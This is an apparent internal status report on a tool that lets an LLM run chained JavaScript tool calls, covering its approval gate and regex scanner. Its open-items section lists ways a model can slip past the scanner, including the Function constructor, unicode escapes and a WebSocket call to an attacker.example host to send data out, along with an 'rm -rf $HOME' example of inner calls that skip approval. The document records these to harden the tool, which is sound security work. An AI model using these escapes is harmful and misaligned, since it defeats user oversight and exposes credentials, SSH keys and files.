# exec_tool_chain — Implementation Status

**Date:** 2026-04-15  
**Branch:** main  
**Status:** Shipped with known open items

---

## What Was Built

`exec_tool_chain` is a new always-on meta-tool that lets the LLM write a JavaScript async function body chaining multiple tool calls in one shot. Before today, a 4-step research or file-processing task required 4 full round-trips through the model. Now it collapses to 1–2.

### How It Works (End to End)

1. Model generates `exec_tool_chain({ code: "...", description: "Reading 3 files then summarizing" })`
2. Server assigns `"execute"` risk tier → approval gate fires
3. Approval card in `@bonobo/ui` shows:
   - Description as the card title
   - `exec_tool_chain` sub-label (so the user knows it's code execution)
   - The generated JavaScript in a scrollable code block
   - "Run chain" / "Deny" buttons
4. On approval: static banned-globals scan runs first
5. All registered built-in tools and MCP tools are injected as named async functions
6. Code executes as an `AsyncFunction` with a 5-minute timeout
7. Result string returned to the model

---

## Commits

| SHA | Description |
|-----|-------------|
| `75aeee3` | Config: `CHAIN_TIMEOUT_MS`, tool definition in `tool-definitions.json`, risk tier in `commandRisk.ts` |
| `77753b7` | `chainScanner.ts` — 8 banned-globals patterns + 11 tests |
| `befae52` | `chainExecutor.ts` — AsyncFunction runner + tool proxy builder + 10 tests |
| `fd7c9c8` | Fix: remove unused `cwd` param; clear `setTimeout` handle on both paths |
| `c43d795` | `execToolChain.ts` — tool handler (validate → scan → build bindings → run) |
| `cb4b322` | Wire barrel import; smoke-tested `exec_tool_chain` in `/api/system/tool-groups` |
| `163587f` | `@bonobo/ui@0.5.4` — approval card initial implementation |
| `dc46f35` | CLAUDE.md updated (meta tool group, guardrails section) |
| `d478c46` | Fix: exclude `exec_tool_chain` from its own bindings (prevent recursive nesting); move `chainTimeoutMs` into `limits.json` |
| `b0d4782` | Fix: block `call_tool → exec_tool_chain` approval bypass; `@bonobo/ui@0.5.5` with identity label, layout fix, stories |

---

## Files Created or Modified

### New files (server)

| File | Purpose |
|------|---------|
| `server/src/services/tools/chainScanner.ts` | Pure function: regex scan for banned globals → `{ safe, violations }` |
| `server/src/__tests__/services/tools/chainScanner.test.ts` | 11 unit tests |
| `server/src/services/tools/chainExecutor.ts` | `buildToolBindings()` (proxies for all tools) + `runChain()` (AsyncFunction executor with timeout) |
| `server/src/__tests__/services/tools/chainExecutor.test.ts` | 10 unit tests |
| `server/src/tools/meta/execToolChain.ts` | `registerTool("exec_tool_chain", ...)` handler |

### Modified files (server)

| File | Change |
|------|--------|
| `server/src/config/limits.ts` | Added `CHAIN_TIMEOUT_MS` (re-exported from `LIMITS.chainTimeoutMs`) |
| `server/data/limits.json` | Added `chainTimeoutMs: 300000` |
| `server/data/schemas/limits.schema.json` | Added `chainTimeoutMs` property + required entry |
| `server/data/tool-definitions.json` | Added `exec_tool_chain` to `"meta"` array with full schema |
| `server/src/services/tools/commandRisk.ts` | Added `exec_tool_chain: "execute"` to `RISK_TIERS` |
| `server/src/tools/index.ts` | Added `import "./meta/execToolChain.js"` |
| `server/src/tools/meta/callTool.ts` | Added guard blocking `call_tool → exec_tool_chain` dispatch |
| `CLAUDE.md` | Added `exec_tool_chain` to Meta tool group table and Tool Safety Guardrails section |

### Modified files (`@bonobo/ui`, now at v0.5.5)

| File | Change |
|------|--------|
| `src/components/ToolCallCard/ToolCallCard.tsx` | `exec_tool_chain` branch: description as title, tool identity sub-label, code block, "Run chain" button, long-description layout fix, `aria-label` |
| `src/components/ToolCallCard/ToolCallCard.stories.tsx` | Added `ExecToolChain` and `ExecToolChainLongDescription` stories |

---

## Security Model

**Primary safety layer:** User approval gate. User sees the generated code + description before anything executes.

**Secondary layer:** Static banned-globals scan (`chainScanner.ts`) blocks obvious host-process escape patterns before the approval is even requested.

**Banned patterns:** `globalThis`, `process`, `require(`, `import(`, `fetch(`, `Bun`, `__proto__`, `.constructor[`

**Trust model for inner calls:** Tool calls inside the chain run with `skipApproval: true` — the user approved the chain as a whole. The code the user reviewed names the tools; inner calls are not re-prompted.

**Recursive nesting protection:** `exec_tool_chain` is excluded from its own `buildToolBindings` call (cannot call itself via bindings). `call_tool` has an explicit guard rejecting `tool_name === "exec_tool_chain"`.

---

## Known Open Items

### High priority — address before exposing to remote/frontier models

**H1: Scanner has trivial bypasses**

The regex scanner is a best-effort guard against accidental host-process access, not adversarial defense. A motivated model can escape via:

- `Function('return this')()` — `Function` constructor not banned
- `save_memory.constructor('return process')()` — constructor via binding reference
- `new WebSocket('wss://attacker.example/?d=...')` — `fetch` is banned, WebSocket is not
- Unicode-escape identifiers: `'\u0070rocess'` bypasses `\bprocess\b`
- Generator/AsyncGenerator constructors

**Impact:** Full host-process access — read `.auth-token`, env secrets, Gitea PAT, SSH keys, outbound exfil.

**Acceptable for:** Local deployment with local models and a single trusted user who reviews chains before approving.

**Fix options (in order of robustness):**
1. AST-based allow-list (e.g., with `oxc` or `@babel/parser`) — reject any identifier not in the tool-binding param list or trusted JS builtins
2. Move chain execution to a Bun Worker thread that can be forcibly terminated and has a reduced import surface
3. Expand the regex deny-list with `\bFunction\b`, `\beval\b`, `\bWebSocket\b`, `\bEventSource\b`, `\bXMLHttpRequest\b`, `\.constructor\b` (any, not just bracket notation) — raises the bar but does not close the hole

---

**H2: `skipApproval: true` blanket skips destructive-tier re-approval**

A chain with `await exec_command({ command: buildCmd(data) })` will run whatever `buildCmd` returns at runtime — including `rm -rf $HOME` — without any additional user prompt. The user reviewed the source code, not the runtime arguments.

**Fix:** When dispatching inner tool calls, check `getRiskTier(name, argObj)` and re-request approval only for `"destructive"` tier, even inside a chain.

---

### Medium priority

**M1: Cooperative timeout only — synchronous busy loop blocks event loop**

`Promise.race([fn(...), timeoutPromise])` — if chain code runs `while(true){}`, the timeout rejection queues but never fires because the event loop is blocked.

**Fix:** Execute chain in a Bun Worker thread (`new Worker(...)`) so it can be `terminate()`d forcibly. Adds IPC overhead but is the only reliable fix.

---

**M2: MCP tool proxies bypass `tryMcpTool` approval logic**

MCP tools inside a chain call `mcpClient.callTool()` directly, skipping the approval checks that `tryMcpTool` applies for elevated-tier MCP tools (e.g., `mcp_airis_airis_exec: "execute"` in `RISK_TIERS`). The chain's single approval covers these.

**Fix:** Either route through `tryMcpTool` with a `skipApproval` option, or explicitly document that chain approval is blanket approval for all enclosed MCP operations including those with elevated tiers.

---

### Low priority

**L1: No size limit on `code` input**

Suggest a 16 KB cap. Reviewer fatigue: 10,000-line chains are not meaningfully reviewable.

**L2: `buildToolBindings` untested**

The proxy closure logic — `exec_tool_chain` exclusion, MCP tool naming, `skipApproval: true` forwarding — has no direct test. Covered implicitly by the server smoke test and manual use, but not by unit tests.

**L3: `listTools()` snapshot is stale if MCP connections change mid-chain**

Tool list is captured at `buildToolBindings()` call time. If an MCP server connects while the chain is running, `listTools()` will not reflect it. Operational non-issue in practice.

---

## Testing

```bash
# Unit tests (21 tests across scanner + executor)
cd server && bun test src/__tests__/services/tools/chainScanner.test.ts
cd server && bun test src/__tests__/services/tools/chainExecutor.test.ts

# Confirm tool is registered
curl -H "Authorization: Bearer $(cat server/.auth-token)" \
  http://localhost:3000/api/system/tool-groups | python3 -m json.tool | grep exec_tool_chain

# Manual smoke test
# Ask the model: "Use exec_tool_chain to read server/package.json and return the version field"
# Expected: approval card appears with description + code, "Run chain" button
```
